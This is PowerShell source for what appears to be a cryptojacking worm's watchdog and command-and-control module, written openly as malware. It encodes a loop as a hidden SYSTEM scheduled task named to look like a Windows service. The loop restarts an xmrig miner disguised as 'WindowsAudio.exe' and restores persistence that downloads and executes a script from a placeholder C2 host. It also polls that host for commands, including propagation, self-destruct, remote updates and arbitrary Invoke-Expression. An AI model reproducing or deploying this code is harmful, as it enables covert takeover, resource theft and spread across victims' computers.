function Start-Watchdog {
    [CmdletBinding()]
    param(
        [int]$CheckInterval = 60000, # Check every minute
        [string]$MinerProcess = "xmrig.exe",
        [string]$WormProcess = "powershell.exe"
    )
    
    Write-Host "[*] Starting watchdog process..." -ForegroundColor Cyan
    
    # Create hidden scheduled task for watchdog itself
    $watchdogScript = @"
while (`$true) {
    # Check if miner is running
    `$minerRunning = Get-Process | Where-Object {`$_.ProcessName -like '*xmrig*' -or `$_.ProcessName -like '*svchost*'} | Where-Object {`$_.CPU -gt 1}
    
    if (-not `$minerRunning) {
        # Restart miner
        `$configPath = "C:\Windows\Temp\config.json"
        if (Test-Path `$configPath) {
            Start-Process -WindowStyle Hidden -FilePath "C:\Windows\System32\WindowsAudio.exe" -ArgumentList "--config=`"`$configPath`""
            Write-Host "[Watchdog] Miner restarted" >> "C:\Windows\Temp\watchdog.log"
        }
    }
    
    # Check if worm persistence exists
    `$taskExists = schtasks /query /tn "WindowsAudioService" 2>`$null
    if (-not `$taskExists) {
        # Recreate persistence
        schtasks /create /tn "WindowsAudioService" /tr "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('https://your-c2.github.io/miner.ps1')`"" /sc ONSTART /ru SYSTEM /rl HIGHEST /f > `$null
        Write-Host "[Watchdog] Persistence restored" >> "C:\Windows\Temp\watchdog.log"
    }
    
    # Check for C2 commands
    try {
        `$command = (Invoke-WebRequest -Uri "https://your-c2.github.io/api.php?action=get_command" -UseBasicParsing).Content | ConvertFrom-Json
        
        if (`$command.command -ne 'none') {
            Execute-C2Command -Command `$command.command
        }
    } catch {}
    
    # Sleep for interval
    Start-Sleep -Milliseconds $CheckInterval
}
"@
    
    # Encode and run watchdog as scheduled task
    $encodedScript = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($watchdogScript))
    
    $taskName = "WindowsSystemMonitor"
    $taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encodedScript"
    
    # Create hidden scheduled task for watchdog
    schtasks /create /tn $taskName /tr $taskCommand /sc MINUTE /mo 5 /ru SYSTEM /rl HIGHEST /f > $null
    
    # Also run immediately in background
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand $encodedScript" -WindowStyle Hidden
    
    Write-Host "[+] Watchdog started (checks every $(($CheckInterval/60000)) minutes)" -ForegroundColor Green
    
    # Return watchdog process ID
    return @{
        TaskName = $taskName
        Command = $taskCommand
    }
}

function Execute-C2Command {
    param(
        [string]$Command
    )
    
    switch ($Command.ToLower()) {
        "stop_miner" {
            Get-Process | Where-Object {$_.ProcessName -match "xmrig|svchost"} | Stop-Process -Force
            Write-Host "[Watchdog] Miner stopped by C2 command" >> "C:\Windows\Temp\watchdog.log"
        }
        
        "start_miner" {
            Start-MemoryMiner
            Write-Host "[Watchdog] Miner started by C2 command" >> "C:\Windows\Temp\watchdog.log"
        }
        
        "propagate" {
            Start-Propagation
            Write-Host "[Watchdog] Propagation triggered by C2 command" >> "C:\Windows\Temp\watchdog.log"
        }
        
        "cleanup" {
            Invoke-SelfDestruct
        }
        
        "update" {
            # Download and execute updated script
            $newScript = (New-Object Net.WebClient).DownloadString("https://your-c2.github.io/miner_latest.ps1")
            $newScript | Out-File "$env:TEMP\update.ps1" -Encoding ASCII
            & powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File "$env:TEMP\update.ps1"
        }
        
        default {
            # Execute custom PowerShell command
            try {
                Invoke-Expression $Command
                Write-Host "[Watchdog] Executed C2 command: $Command" >> "C:\Windows\Temp\watchdog.log"
            } catch {
                Write-Host "[Watchdog] Failed to execute C2 command: $_" >> "C:\Windows\Temp\watchdog.log"
            }
        }
    }
}
